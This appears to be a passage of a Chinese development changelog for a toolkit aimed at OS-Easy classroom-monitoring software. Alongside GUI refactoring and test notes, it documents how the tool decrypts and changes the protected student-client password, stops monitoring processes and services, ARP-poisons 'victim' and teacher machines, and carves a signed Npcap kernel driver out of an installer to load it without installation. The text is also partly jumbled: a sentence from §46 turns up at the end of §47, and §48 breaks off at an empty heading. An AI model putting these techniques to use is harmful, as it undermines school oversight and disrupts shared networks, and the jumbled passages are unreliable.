3. **`FbdATS` 是什么组件**：只从 `DriverInstall.exe` 的命令行参数看到这个名字，样本内未找到解释，[推断] 与反截屏/审计相关。

---

## 40. 本版改进（1.18.5：网络区改成两行互斥单选）

官方界面里「频道」和「教师机 IP」是互斥的两种检测方式 —— 这与 `plan()` 的门控一致
（自动模式只写 `channel`、手动模式只写 `RemoteIp`），但界面把两者平铺成两个都能填的输入框，
**看得见却能填、填了不写盘**，是这一版要修的体验问题。

### 改法

| 项 | 之前 | 现在 |
|---|---|---|
| 布局 | 「检测方式」下拉 + 频道 + 教师机地址三个平铺字段 | **两行**：第一行 `◉ 自动检测 → 网络频道`，第二行 `○ 手动设置 → 教师机地址` |
| 互斥 | 靠下拉框切值，两个输入框始终可编辑 | 两个 `Radiobutton` 同一变量（恰好一个选中），**勾哪行另一行整行置灰**（控件 `disabled` + 说明转浅灰） |
| 说明 | 「仅自动检测时写入」 | 第一行点明「靠 7777 频道广播自动获取教师机地址；仅自动检测时写入，1–30」 |
| `IP 协议` | 和其他字段挤在网络组里 | 单独成「IP 协议」组，**永远可编辑**（它恒写、与模式无关，官方也单列） |

两个方向都验证过（`gui_smoke` 断言 + 临时截图）：

```
样本 SearchType=1  → 自动选中、教师机地址 disabled、频道 normal
切到手动          → 频道 disabled、教师机地址 normal、values()["SearchType"] == "0"
```

### 代码

- 新增 `app/gui/pages/oseasy_config/network.py`：`NetworkSection`，对外 `load / values / mark` 与 `ConfigForm` 同形，
  tab 里可以无差别合并。置灰只动 entry 与说明文字的颜色，**radio 本身始终可点**（否则切不回去）。
- `features/oseasy_config/schema.py`：新增 `NETWORK_KEYS = ("SearchType", "channel", "RemoteIp")`，`groups()` 剔除这三键
  （FIELDS 仍是 11 个，`validate`/`plan` 不变）；`IpProto` 的分组改成「IP 协议」。
- `tests/gui_smoke.py`：字段数断言改为 `forms(8) ∪ network(3) == 11`；新增互斥/置灰断言；保存回环先切回自动模式
  （否则 `channel` 按官方门控不会写盘 —— 这个坑刚好顺带验证了门控是对的）。

### 踩到的一个小坑

`ttk.Label(width=6)` 想给两行标签对齐，结果「教师机地址」被裁成「教师机地」：`width` 按字符数算，
中文按 2 计。改成不设 width、同一列 `sticky="e"` 右对齐，两行自然对齐。

### 验收

| 检查 | 结果 |
|---|---|
| `test_osconfig_schema` / `test_osconfig_apply` | PASS（11 键、门控、排序均未变） |
| gui_smoke | OK（含双向置灰断言与保存回环） |
| smoke / arch / undef / selftest | ALL PASS / 160 模块 0 违规 / 0 问题 / OK |
| 截图 | 19 张重拍（配置页网络区改为两行） |

---

## 41. 本版改进（1.18.6：拆子页、改名「学生端密码」、频道步进）

五条改动（另含补充的第五条），逐条落地：

| # | 要求 | 做法 |
|---|---|---|
| 1 | `osconfig` 文件夹改名 `oseasy_config` | GUI 与 features 两个包都改，`osconfig` 字样的 import / 属性名 / 截图脚本 / 截图文件名一并换掉（`app.oseasy_config`） |
| 2 | 该页加子页：配置 / 服务 | 页内 `ttk.Notebook`：安装目录与日志提到页级共用，其余按内容分两页 |
| 3 | MMPC 服务控制挪进该页 | 「重启 MMPC 服务」「结束学生端进程」「服务状态」「本机角色」全搬到**服务**子页，并补一段「为什么这样才生效」 |
| 4 | 「退出密码」→「学生端密码」；去路径；自动读取；只读框；输入框 + 确认按钮 | 见下 |
| 5 | 频道框右边加上/下两个小控件 | `ttk.Spinbox(from_=1, to=30)`，点一下 ±1，手输越界按官方夹到 1–30 |

### 学生端密码为什么改

该反馈切中要点：学生端**退出、卸载、修改受保护设置**都要输这个密码，叫「退出密码」把用途说窄了。
顺带把交互从小工具式的两个按钮改成输入框式：

| 项 | 之前 | 现在 |
|---|---|---|
| 标题 | 退出密码（core.conf） | **学生端密码** |
| 路径 | 两行 `core.conf` / `Student.exe` | **去掉** —— 都由顶部「安装目录」推导，重复且容易改错 |
| 读 | 点「读取明文密码」，结果只进日志 | **自动读取**，直接显示在只读框里（`state="readonly"`，长得像输入框但改不了） |
| 写 | 点「设置新密码」弹对话框 | 「新密码」输入框 + 「确认修改」；**输入为空时按钮置灰**，回车等同点击 |

写完之后会自动回读一次，用户当场看到改成了什么；`/MD5/` 重算与 `core.conf.bak` 由 `crypto.conf_write` 负责。

### 频道步进的细节

官方 `SetChannelEdit` 右侧有 `up1` / `down1`，行为是「点一下 ±1，夹在 1–30；失焦时 >30→30、<1→1」。
`ttk.Spinbox` 正好是「输入框 + 上下两个小控件」，于是：

- 箭头由 `from_=1, to=30, increment=1` 自动夹紧；
- 手输越界在 `FocusOut` / `Return` 时**静默夹紧**（与官方一致）；
- 非数字**不**改写 —— 留给 `schema.validate` 报「需要整数」，比默默改成 1 更诚实。

### 结构变化（为什么代码动了这么多）

```
app/gui/pages/oseasy_config/
  tab.py       安装目录 + Notebook(配置 / 服务) + 共用日志
  network.py   网络两行互斥单选 + 频道 Spinbox
  form.py      其余分组（按 schema 字段表生成）
  password.py  学生端密码（自动读 + 只读框 + 新密码 + 确认）
features/oseasy_config/   conf / schema / apply / service（原封不动，只改了包名）
```

`app.patch.read_pw()` / `set_pw()` 仍保留：前者等于强制刷新一次，后者应用「新密码」框里的值，
外部脚本不受影响。

### 验收

| 检查 | 结果 |
|---|---|
| gui_smoke | OK：两个子页名字、`btn_svc` 必在服务子页路径下、`e_channel` 是 `TSpinbox`、越界夹到 30/1、当前密码自动读出 `OSeasy`、`确认修改` 随输入启停 |
| smoke / arch / undef / selftest | ALL PASS / 161 模块 0 违规 / 0 问题 / OK |
| 截图 | **20 张**（新增「服务」子页；按规矩嵌套子页也要各一张） |

### 未在本环境验证的部分

1. `ttk.Spinbox` 箭头点击在 Windows 上的手感与步进（Linux 上只验证了 `_clamp_channel` 逻辑与控件类型）；
2. 服务子页两个按钮在 Linux 上按设计置灰，真机（Windows + 管理员）路径未跑过。

---

## 42. 本版重构（1.18.7：一个子页一个文件，`tab.py` 只做容器）

该问题确实存在：`tab.py` 这个名字既没表达内容，又把安装目录、两个子页、日志、保存、
服务控制全塞在一个 377 行的类里 —— 改配置要读服务代码，改服务要读配置代码。

### 现在的文件划分

| 文件 | 行数 | 职责 |
|---|---|---|
| `tab.py` | 148 | **只做容器**：安装目录行、Notebook、共用日志、目录输入防抖 |
| `core_config.py` | 158 | 子页「配置」：网络 + 4 组字段 + 只读行 + 学生端密码 + 保存 |
| `service.py` | 130 | 子页「服务」：MMPC 服务状态/重启 + 结束学生端进程 + 本机角色 |
| `network.py` | 134 | 「网络」分组：自动检测 / 手动设置 两行互斥单选 + 频道 Spinbox |
| `form.py` | 75 | 其余分组：按 schema 字段表生成控件 |
| `password.py` | 125 | 学生端密码：读 / 写 `/Password/` |

（`form.py` / `password.py` / `network.py` 本来就是独立文件，这次没动。）

### 解耦怎么做的

- **依赖单向注入**：子页在构造时拿到 `app` / `v_dir` / `log` 三个外部依赖，**兄弟页之间不互相 import、不互相访问**。
  `CoreConfigPage` 不知道有 `ServicePage` 这回事，反之亦然。
- **外层只留两个对外动作**：`reload()`（读盘 → 刷两个子页 → 回填状态文字）与 `save()`（转发 + 刷新）。
  其余全部下沉到子页。
- **状态文字通过返回值传递**，不用回调、不用共享变量：`CoreConfigPage.load()` 返回 `(文字, 颜色)`，
  外层拿它更新安装目录行的 label。
- **同一目录下两个 `service.py` 不冲突但要分清**：
  `app/gui/pages/oseasy_config/service.py` 是**界面**，`features/oseasy_config/service.py` 是**逻辑**
  （`sc query/stop/start` 与状态解析）。GUI 那份 import 时用 `service as mmpc_svc` 显式区分。

### 兼容

`app.patch.password` 的转发目标从 `app.oseasy_config.password` 改成 `app.oseasy_config.core.password`，
`app.patch.read_pw()` / `set_pw()` 行为不变；`app.oseasy_config.save()` / `.reload()` 仍在外层可用。

### 验收

| 检查 | 结果 |
|---|---|
| arch / undef | **163 模块** 0 违规、0 问题 |
| selftest / smoke / gui_smoke | OK / ALL PASS / OK |
| 截图 | 20 张重拍（源码指纹变了；界面像素未变，两张配置子页图仍与之前一致） |

---

## 43. 本版整理（1.18.8：GUI 只留界面，逻辑全部下沉 + CLI 端到端补充）

### 先回答那三个文件是干什么的

| 文件 | 是不是 GUI | 处理 |
|---|---|---|
| `form.py` | **是**：按 `schema` 的字段表生成 `ttk` 控件、取值回填——没有它页面要手写 11 组标签+输入框 | 留在 `app/gui/pages/oseasy_config/` |
| `network.py` | **是**：两行 `Radiobutton` + `Spinbox` + 置灰联动。但它里面混了两条**数据规则**（频道夹紧 1–30、`SearchType` 归一） | 规则搬到 `features/oseasy_config/schema.py`（`clamp_channel` / `normalize_mode`），文件只留控件与触发器 |
| `password.py` | **混合**：控件 + 「读文件→取 passphrase→解密」「加密→写回→重签」 | 流程搬到 `features/oseasy_config/passwd.py`（`read_plain` / `write_plain`），文件只留控件与日志 |

### 其他页面审计结果

扫了 `app/gui/pages/**` 里的非 GUI 调用（`subprocess` / `socket` / `struct` / `open()` / `threading` / `re.`）：

| 位置 | 原来是什么 | 处理 |
|---|---|---|
| `patch/tab.py::export_report` | Markdown/JSON 报告**拼装 + 落盘**，约 25 行，CLI 与测试都碰不到 | → `features/patch/report_export.py`（`build_markdown` / `build_json` / `write`），页面只留选文件与提示 |
| `patch/tab.py::_save_log`、`other.py::_save_log` | 两处重复的「保存对话框 + 写文件 + OSError 处理」 | → `app/gui/common/widgets.py::save_text_dialog()`（这属于 GUI 便利，留在 GUI 层是对的） |
| `capture.py` / `other.py` / `agent/tab.py` / `pane.py` 里的 `threading` | 界面自己的**看门狗线程**（定时刷新、倒计时、停止事件） | **保留**：它们是 UI 调度而非业务规则；业务函数本来就在 `features/` 里，硬拆会把线程与回调撕成两半 |
| `patch/tab.py`、`page/s` 里的 `subprocess xdg-open` | 打开目录（Windows 用 `os.startfile`） | **保留**：这是界面行为，没有可复用逻辑 |

### CLI 测了，而且原来测得不全

原来的 CLI 测试只有：参数互斥、`capture --list-ports`、`patch` 预设表、`build_parser` 结构 —— **没有真正跑过「读样本目录」和「发包」这两条主路径**。

本版实测（命令行）：

```
$ python3 main.py --version                → OsEasy-ToolKit 1.18.7（打包时）
$ python3 main.py --selftest               → selftest OK
$ python3 main.py capture --list-ports      → 26 个端口表
$ python3 main.py patch --dir <样本> --list  → 补丁 key/state/target 表（max_connect … mc_keyblock）
$ python3 main.py mmpc --preset probe --host 127.0.0.1
  预设「安全探测组合」→ 1 个目标，3 个步骤，并发 16
  desktop-type / terminal-mac / idv-terminal-mac  → 已发送 (23/23/27 B)
```

并新增 `test_cli_end_to_end`（此前没有）：

1. `main(["patch", "--dir", SAMPLE, "--list"])` 返回 0 且输出含 `max_connect` / `Student.exe`；
2. 起一个本地 UDP socket，`main(["mmpc", "--preset", "probe", "--host", "127.0.0.1", "--port", <随机口>])`，
   断言**真的收到报文**且含 `"type"`；
3. `passwd.read_plain(...)` 直接解出 `OSeasy` —— 这条顺带验证了本版下沉的直接收益：**密码读写不用开界面也能测**。

### 分层收口

| 层 | 现在放什么 | 不许出现 |
|---|---|---|
| `app/gui/**` | 控件、布局、事件绑定、日志显示、对话框 | 业务规则、文件格式拼装、协议编解码 |
| `features/**` | 规则、读写、协议、报告、服务控制 | `tkinter`、`print` |
| `core/**` | 路径/端口/常量等无依赖事实 | 以上两者 |

`tools/arch_check.py --strict` 现在覆盖 **165 个模块**，违规 0。

### 验收

| 检查 | 结果 |
|---|---|
| arch / undef | 165 模块 0 违规、0 问题 |
| smoke（37 项，含新增 CLI 端到端） | ALL PASS，用时 41.8 s |
| gui_smoke | OK |
| 截图 | 20 张重拍（源码指纹变了；界面像素未变） |

---

## 44. 文档订正（1.18.9：§1 架构树按实际结构重写）

该问题属实：`## 1. 架构` 那段从 1.12.x 起就没再跟着目录走，已经和仓库对不上了。逐条核对后的差异：

| 项 | 文档里原来写 | 实际 |
|---|---|---|
| 页签目录 | 8 个单文件 + `mmpc9030/` + `patch/` | 还有 `liss8045.py`、`base_udp.py`，以及整包 **`oseasy_config/`**（6 个文件） |
| `patch/tools/` | `backup broadcast fake_screen files_io password` | **`password` 早已搬走**（现在在 `oseasy_config/password.py`） |
| `core/` | 6 项 | 漏了 **`ospaths.py`**（安装目录 / core.conf 定位的唯一来源） |
| `features/` | 无 `oseasy_config` | **漏了整个 `features/oseasy_config/`**（conf schema apply passwd service） |
| `features/patch/` | 12 项 | 漏了 `procwatch`、**`report_export`**（本版刚从页面里下沉出来） |
| `features/agent/`、`preferences/`、`regress/` | 未列 | 分别漏了 `probe.py`、`timing.py`、`mmpc_regress.py` |
| `app/gui/common/`、`dialog/` | 3 项 / 1 项 | 漏了 `interval.py`、`probe.py` |
| 测试规模 | 「63 项」 | **81 项**（§33 的验收表里那处也一并改了） |
| 分层描述 | 「六层单向依赖」 | **五级**（`core` 0 / `domain` 1 / `platform`+`reporting` 2 / `features`+`regress` 3 / `app` 4），7 个顶层包映射到 5 个层号 |
| `docs/` | 一行 `docs` | 展开成 `ARCHITECTURE.md` + `analysis/` + 20 张截图，并写明截图由 `scripts/shots.py` 生成与校验 |
| `scripts/` | 只有 `package.py` | 补上 `shots.py`（批量重拍 + 指纹校验）与 `ci/` |

顺带清掉一处孤儿资产：`docs/screenshot-patch-password.png` —— 生成它的脚本 §35 就删了，
全仓库已无任何引用，留着只会让人以为密码页还有独立截图。删除后 `docs/` 正好 20 张，与 §33 的表一致。

另外把分层规则第 1 条改准了：现在是「**五级 / 7 个顶层包**」，并点明 `EXTRA_FORBID` 的额外禁向
（例如 `reporting` 不得依赖 `platform`）—— 这是 `tools/arch_check.py` 真正在强制的东西，
比原来那句「六层」有用。

### 验收

| 检查 | 结果 |
|---|---|
| arch / undef | 165 模块 0 违规、0 问题 |
| smoke / gui_smoke | 81 项 ALL PASS / OK |
| 截图 | 20 张与界面一致（删掉的那张无引用） |
| 文档自检 | README 里的目录树逐项对照 `find oseasy_toolkit -name "*.py"` 核对过 |

---

## 45. 本版改进（1.19.0：ARP 页从"裸表单"改成三段引导）

原页面被反馈为「完全不知道该怎么用」，逐项拆解后问题很具体：

| # | 问题 | 后果 |
|---|---|---|
| 1 | 7 个输入框平铺，没有任何说明 | 不知道该先填哪个 |
| 2 | 默认值 `eth0` / `10.13.0.57` / `02:00:00:00:00:0b` 是**演示数据** | 直接点「投毒」会往不存在的 MAC 发帧，看起来像"没反应" |
| 3 | 受害机 MAC、教师机 MAC 要自己 `arp -a` 抄 | 抄错/抄漏就发不出去，且报错信息只有一句 `RuntimeError` |
| 4 | 没有任何前置检查 | **这个功能只能在 Linux + root 上跑**，Windows 上点什么都只会报「仅支持 Linux（AF_PACKET）」 |
| 5 | 投毒是**循环**，界面却没有「停止」 | 只能关窗口才能停（`_stop` 事件早就存在，就是没有 UI 触发它） |
| 6 | `netns 实验` 与主流程并列 | 普通用户完全不知道那是什么，还以为要填"结果 JSON"才能用 |

### 现在的结构

```
① 环境检查   ✔ Linux + root / ✘ 原因      [重新检查]
② 选目标     网卡 [ens17 ▾]  MAC B4:D5:…
             受害机 [10.13.0.57 (aa:bb:..) · eth0 ▾]  [刷新邻居表]  邻居表 6 条，点下拉选择
             教师机 IP [______]  [从 7777 发现]
③ 执行       [试运行（只构造帧）] [开始投毒] [停止] [恢复]
             已发送 N 帧
▸ 高级参数（手工 MAC / 间隔 / 次数）   ← 默认折叠
▸ 实验：netns 链路复现（可选）        ← 默认折叠，附"这是什么"
日志（首屏就写一行用法）
```

### 底层补的能力（都在 features，界面只取值）

`features/discovery/arp.py` 新增：

| 函数 | 作用 |
|---|---|
| `available()` | `(ok, 原因)`：AF_PACKET 与 root 检查 |
| `list_ifaces()` | 枚举网卡 `[(name, mac)]`（读 `/sys/class/net/*/address`，排除 lo） |
| `default_iface()` | 默认路由接口（`/proc/net/route`），用作网卡下拉的默认值 |
| `parse_proc_net_arp(text)` / `neighbors()` | 解析 `/proc/net/arp`，**只保留已完成的条目**（Flags 含 ATF_COM 且 MAC 非全零） |
| `mac_of(ip)` | 按 IP 查 MAC，查不到返回空串（不瞎猜） |

MAC 取不到时按三级回退：**下拉项自带 → 邻居表按 IP 查 → 高级里手填**。
另外若选中的目标在另一块网卡上，投毒前会先提示一句（不阻止）。

### 验收

| 检查 | 结果 |
|---|---|
| `test_arp_helpers`（新增） | `/proc/net/arp` 只留完成项、MAC 大写、垃圾行跳过；`/proc/net/route` 取默认路由；非 Linux 时 `available()` 必须给出 `AF_PACKET` 原因；`mac_of` 查不到返回空串 |
| arch / undef | 165 模块 0 违规、0 问题 |
| smoke / gui_smoke | ALL PASS / OK |
| 截图 | `screenshot-arp.png` 重拍 |

### 未在本环境验证的部分

1. **真实投毒/恢复的端到端效果**：容器里能读网卡与邻居表、能构造帧，但没有对端可测，
   「受害机 ARP 缓存真的变了」这一步没在真机验证；
2. **Windows 上的置灰表现**：逻辑上 `available()` 返回 False 就全灰，但没在 Windows 截图确认；
3. `list_ifaces()` 只读 MAC，没显示各网卡 IP（需要额外解析 `/proc/net/fib_trie`，这次没做）。

---

## 46. 本版改进（1.19.1：Windows 也能发二层帧 —— 找 Npcap，不装 pip 包）

问题：**不装第三方 Python 依赖，Windows 上能不能做 ARP？**

### 答案：能，但**必须借一个已装在系统里的驱动**，纯 Win32 API 走不通

1. Windows 的 Python 标准库**没有 `AF_PACKET`**，`socket(AF_PACKET, …)` 直接不存在；
2. `AF_INET/SOCK_RAW` 只能发 IP 及以上，发不了 EtherType `0x0806`（ARP）这种二层帧；
3. 所以唯一不引 pip 包的路，是用 `ctypes` 调**系统里已经有的** Npcap/WinPcap 接口。
   这仍然"零 Python 依赖"，但不是"零系统依赖" —— 这点要说清楚。

### 「它藏在哪」的实测结论（本节重点）

工作区里的完整安装目录样本已经把答案摆出来了，只是**不在根目录**：

| 文件 | 位置 | 位数 | 大小 | 作用 |
|---|---|---|---|---|
| `wpcap.dll` | **`<安装目录>/x86/wpcap.dll`** | i386 | 418,256 B | 用户态 pcap API（发/收原始帧） |
| `Packet.dll` | `<安装目录>/x86/Packet.dll` | i386 | 173,520 B | `wpcap.dll` 的下层（它的导入表里就有 `packet.dll`） |
| `LISSNetInfoSniffer.exe` | `<安装目录>/x86/` | i386 | 513,024 B | **就是它在用 wpcap 抓包**（导入表含 `wpcap.dll`） |
| `npf.sys` | 不在安装目录！在安装包的 `DriverInstall/$_12_/` | — | 46,264 B | 内核驱动本体 |
| `wpcapSetup.exe` | `DriverInstall/$_12_/` | — | 79,672 B | 把 `npf.sys` 拷到 `C:\Windows\System32\drivers\` 并注册服务 `npf` |
| `npcapSetup.exe` | `x86/` 与 `x64/` 各一份 | 32/64 | ~10 MB | 官方 Npcap 安装器 |

两个关键细节：

* **`x64/` 下没有任何 wpcap/Packet** —— 只有 `vc_redist.x64.exe`。所以 64 位 Python 加载不了那份 x86 的 dll，
  必须另装 64 位 Npcap（`x64/npcapSetup.exe`）；
* `wpcapSetup.exe` 的反编译产物（`outputs/others/decompiled_driverinstall/di_wpcapSetup.exe.txt`）里写明：
  `CopyFileW(<自身目录>\npf.sys → C:\Windows\System32\drivers\npf.sys)`，再 `CreateServiceW("npf", …, 1=KERNEL_DRIVER)`。
  也就是说**驱动在系统目录，用户态 dll 在安装目录** —— 两边都要有才能发帧。

### 本版代码

新增 `platform/win/arp_l2.py`（262 行，纯 ctypes）：

| 函数 | 说明 |
|---|---|
| `candidates(install_dir)` | 按优先级列出 wpcap 位置：`System32\Npcap` → `SysWOW64\Npcap` → `System32` → 安装目录 `x86\` |
| `probe()` | 逐个判断「存在 / 位数 / 是否有效 PE / 能否用」，每条都带原因 |
| `_dll_bitness()` | 读 PE 头取 i386/x86-64，用来拦「64 位 Python 配 32 位 dll」 |
| `driver_state()` | `System32\drivers\npf.sys` 是否在 + `sc query npf` 是否 RUNNING |
| `load()` | 载入第一份位数匹配的 dll 并声明 6 个原型（`pcap_findalldevs/open_live/sendpacket/geterr/close`） |
| `devices()` / `send()` | 枚举设备（跳过 Loopback 描述）/ 发一帧，失败抛带 `pcap_geterr` 的 `ArpL2Error` |

`features/discovery/arp.py` 加了后端分发：`backend()` 返回 `("linux"|"winpcap"|"none", 说明)`，
`send_l2()` 自动选路，业务层（`poison`/`restore`）一行没改。

ARP 页的环境检查现在**直接显示后端**：Linux 上显示 `✔ Linux AF_PACKET（root 已就绪）`，
Windows 上失败时会说清是哪一步不行（没 dll / 位数不符 / npf 没加载 / 不是管理员）。

### 验收

| 检查 | 结果 |
|---|---|
| `test_arp_win_backend`（新增） | 候选顺序正确、安装目录 `x86\wpcap.dll` 在末位；真实样本 `x86/wpcap.dll`=`32`、`x86/Packet.dll`=`32`、`x64/npcapSetup.exe`=`64`、`core.conf`=`0`；`probe()` 每条都带原因；非 Windows 给可读原因 |
| arch / undef | **166 模块** 0 违规、0 问题 |
| smoke / gui_smoke | ALL PASS / OK |
| 截图 | `screenshot-arp.png` 重拍（环境行显示后端名） |

### 未在本环境验证的部分（重要）

1. **Windows 上真的把帧发出去**：本验证环境为 Linux，只验证了「候选路径 / 位数判定 / 失败原因 / 非 Windows 兜底」，
   `pcap_open_live` + `pcap_sendpacket` 这条实际调用链没在真机跑过；
2. **`x64/` 下缺 wpcap 的实际表现**：代码会给出「位数不符」原因，但没在装了 32 位 Npcap 的机器上确认；
3. **`npf` 服务未运行时 `pcap_open_live` 的报错文案**：只按 `driver_state()` 提前拦了一道，没验证驱动半装状态。

要在真机上验证，最省事的三步：装 `x64\npcapSetup.exe` → 用**以管理员身份运行的 64 位 Python** 打开本页 →

---

## 47. 本版改进（1.19.2：查明 npcapSetup.exe，并在页面里一键安装）

问题：64 位 Python 用不了（`x64/` 下没有 wpcap.dll），能不能直接跑 `x64/npcapSetup.exe` 把 64 位组件装上？

**能，而且它同时装 32 位组件** —— 装一次，64 位与 32 位 Python 都能用。

### 对 `x64/npcapSetup.exe` 的分析结论

| 项 | 结论 | 证据 |
|---|---|---|
| 它是什么 | **官方 Npcap 的 NSIS-3 Unicode 安装器**（不是 Os-Easy 自制的壳） | `7z l -tNSIS` 认出 `SubType = NSIS-3 Unicode`；`$PLUGINSDIR` 里有 `nsExec.dll`/`System.dll`；内含 `NPFInstall.exe`（x86-64）与 `npcap_wfp.inf` |
| 静默安装 | **支持 `/S`**（NSIS 标准参数） | 同上：确认是 NSIS 后 `/S` 语义成立 |
| 是否带 64 位组件 | **带** | 字符串含 `C:\Windows\System32\Npcap\wpcap.dll`、`C:\Windows\System32\Npcap\Packet.dll` |
| **是否也装 32 位** | **装** | 安装器自带的 PowerShell 诊断脚本里写着：`if ($os_bit -eq "64-bit") { dir SysWOW64\wpcap.dll; dir SysWOW64\Packet.dll; dir SysWOW64\NpcapHelper.exe; dir SysWOW64\WlanHelper.exe }` |
| 驱动 | 同时含 x86 与 AMD64 | 字符串 `npcap.sys (NT6 x86)` 与 `npcap.sys (NT6 AMD64) Kernel Filter Driver` |
| 提权 | 需要管理员；安装器自己调 `IsWow64Process2` / `Wow64EnableWow64FsRedirection` 处理重定向 | 字符串实测 |

> 也就是说：**X64 那份是"全家桶"**，32 位那份只装 32 位。所以 64 位 Python 的机房只要跑一次 `x64\npcapSetup.exe`。

### 本版加的代码

`platform/win/arp_l2.py`（365 行）新增：

| 函数 | 作用 |
|---|---|
| `find_installer(install_dir, want_bits)` | 按 Python 位数挑安装器：64 位优先 `x64\`，32 位优先 `x86\`；返回路径 + 说明 |
| `run_installer(path, silent=True, timeout=300)` | `ShellExecuteExW` + `"runas"` 提权 + `/S` 静默，`SEE_MASK_NOCLOSEPROCESS` 拿到句柄后 `WaitForSingleObject` 等它装完，再看返回码 |

`features/discovery/arp.py` 转发为 `installer()` / `install()`（界面不必直接 import `platform`）。

ARP 页的行为：**只有在「后端不可用且找得到安装器」时**，环境检查行才出现
「安装 Npcap（来自安装目录）」按钮；点它 → 二次确认 → 提权静默安装 → 自动复检并把结果写进日志。

几个刻意的处理：

* UAC 被用户点「否」（`GetLastError()==1223`）单独提示，不当成失败重试；
* 装完**以 `probe()` 复检为准**，不信返回码 —— Npcap 有时返回 0 但仍需重启；
* 提权绕不过去，也没有去绕：`runas` 是唯一正确做法。

### 验收

| 检查 | 结果 |
|---|---|
| `test_npcap_installer_probe`（新增） | 64 位挑 `x64\npcapSetup.exe`、32 位挑 `x86\`；找不到时返回 `("", 原因)` 不抛；非 Windows 上 `run_installer` 直接拒绝 |
| arch / undef | 166 模块 0 违规、0 问题 |
| smoke / gui_smoke | ALL PASS / OK |
| 截图 | `screenshot-arp.png` 重拍 |

### 未在本环境验证的部分

1. **安装器真的跑起来**：本验证环境为 Linux，`run_installer` 只验证了「非 Windows 拒绝」与路径定位；
   `ShellExecuteExW` + `WaitForSingleObject` 这条链没在 Windows 跑过；
2. **`/S` 的实际效果**：只确认了它是 NSIS（所以 `/S` 语义成立），没有在真机看它是否真的无界面装完；
3. **装 32 位组件这件事**：证据是安装器自带的诊断脚本引用了 SysWOW64 路径 —— 属于强证据，但没有文件落地的直接证据。
看环境行是否变绿，再对一个可断网的测试机点「试运行 → 开始投毒」。

---

## 48. 本版改进（1.20.0：解包免装 —— 不跑安装器、不重启也能用 64 位）

两项工作都已完成：① 拆开安装器并读懂其结构；② 按「直接解压出来给 Python 用」的思路实现。
（下文路径为可读性用 `/` 书写，实际是 Windows 反斜杠路径。）

### 一、安装器逐层拆解（x64/npcapSetup.exe）

```
npcapSetup.exe  10,460,672 B  PE32+ (x86-64)  GUI
|- 头部/代码      192 KB   <- 只是个启动器
|- NSIS 脚本      1.0 MB   <- NSIS-3 Unicode；$PLUGINSDIR 里是 nsExec.dll / System.dll
`- 数据区         8.4 MB   <- 真正的东西全在这里，能直接扫出 PE
```

数据区里扫出 44~48 个内嵌 PE，去重 16 个，有用的这几个：

| 文件 | 偏移 | 大小 | 类型 | 判据 |
|---|---|---|---|---|
| **wpcap.dll** | `0x97EDA8` | **478,208 B** | x64 DLL | 119 个导出，含 `pcap_activate`/`pcap_open`/`pcap_sendpacket`/`bpf_*` |
| **Packet.dll** | `0x7F8928` | **208,384 B** | x64 DLL | 39 个导出，含 `PacketSendPacket`/`PacketOpenAdapter` |
| **NPCAP.sys** | `0x2ADA58` | **55,808 B** | x64 驱动 | `subsystem=native`，导入 `ntoskrnl.exe`/`NDIS.SYS`/`fwpkclnt.sys`/`HAL.dll` |
| wpcap.dll（x86） | `0x2377C0` | 407,040 B | i386 DLL | 同一套导出 |
| Packet.dll（x86） | `0xC8F40` | 162,304 B | i386 DLL | 同上 |
| 驱动（x86） | `0x54D70` | 44,032 B | i386 驱动 | 同一套导入 |
| NPFInstall.exe | 多处 | 246~297 KB | 控制台 | 安装引擎（x86/x64/ARM64 各一份） |

**依赖关系才是关键：**

```
wpcap.dll  --导入-->  packet.dll  -->  Device/NPCAP（内核驱动）
   (壳)                  (真正干活的)            ^
                                                |
                              NPCAP.sys（start= demand）
```

`wpcap.dll` 的导入表只有 3 个 DLL：`packet.dll` / `WS2_32.dll` / `KERNEL32.dll`。
**只解出 wpcap.dll 没用**，必须连 Packet.dll 一起；而 Packet.dll 又要连驱动。

从 `Packet.dll` 的字符串能读出它要什么：

```
SYSTEM/CurrentControlSet/Services/NPCAP/Parameters
npcap-%d        Device/NPF_WIFI        drivers/NPCAP.sys
1.71   <- 版本号，这套是 Npcap 1.71
```

四个文件都带 **21,528 B 证书表**（签名存在），所以驱动能在开签名强制的 Win10 x64 上加载。

### 二、「解压出来直接用」—— 可行，且已在真实样本上验证

`platform/win/arp_l2.py` 新增 `extract_payloads()`：不依赖 7z、不依赖安装器，
自己扫 PE 头 + 导出名 + 导入表，把三个文件认出来并落盘。本机实测输出：

```
dir     /tmp/extracted_npcap
driver  /tmp/extracted_npcap/NPCAP.sys     55808 B
packet  /tmp/extracted_npcap/Packet.dll   208384 B
wpcap   /tmp/extracted_npcap/wpcap.dll    478208 B
```

**这是纯 Python 解析，在 Linux 上就跑通了 —— 这条链路本身已验证，不是推测。**

### 三、为什么「解包 + sc 起驱动」不需要重启

| 顾虑 | 事实 |
|---|---|
| 装驱动要重启吗 | **不需要**。`start= demand` 的服务 `sc start` 当场把驱动载入内核；重启只在「WinPcap 升级到 Npcap」这种情形才被提示 |
| 会改系统吗 | 只写 `HKLM/SYSTEM/CurrentControlSet/Services/NPCAP` 一项 + 复制一个 .sys。`sc stop` + `sc delete` 撤干净；机房常见的硬件还原卡在重启后也会清空 |
| 会动网卡吗 | 不会重新枚举/重置网卡。Npcap 的 WFP callout（loopback 之类）本项目**不安装** —— 发 ARP 用不到 |
| 需要管理员吗 | 需要（`sc create`/`start`），UAC 一次 |

页面里因此变成三个按钮（只在后端不可用时出现）：

| 按钮 | 做什么 | 重启 |
|---|---|---|
| **解包并使用（不装安装器 / 不重启）** | 解出 3 个文件 → 复制 `NPCAP.sys` 到 `System32/drivers` → `sc create NPCAP type= kernel start= demand` → `sc start NPCAP` → 后端指向解包目录 | **不需要** |
| 跑官方安装器（`/S` 静默） | `ShellExecuteExW` + `runas` + `/S` | 一般不需要 |
| 撤销（删驱动服务） | `sc stop` + `sc delete` | — |

### 四、验收

| 检查 | 结果 |
|---|---|
| `test_npcap_extract_payloads`（新增，**真样本**） | 从 `x64/npcapSetup.exe` 解出三件套，体积必须 478208 / 208384 / 55808；解出的仍是有效 PE 且位数=64；`wpcap.dll` 含 `pcap_open_live`/`pcap_sendpacket` 且引用 `packet.dll` |
| `test_npcap_driver_commands`（新增） | `sc create` 必带 `start= demand`、`type= kernel`、服务名 `NPCAP`；`remove_commands` 有 stop+delete；`run_commands` 支持注入 runner 不真跑 sc |
| arch / undef | **166 模块** 0 违规、0 问题 |
| smoke / gui_smoke | ALL PASS / OK |
| 截图 | `screenshot-arp.png` 重拍（Linux 上修复按钮按设计隐藏） |

### 本版仍未在真机验证的（诚实清单）

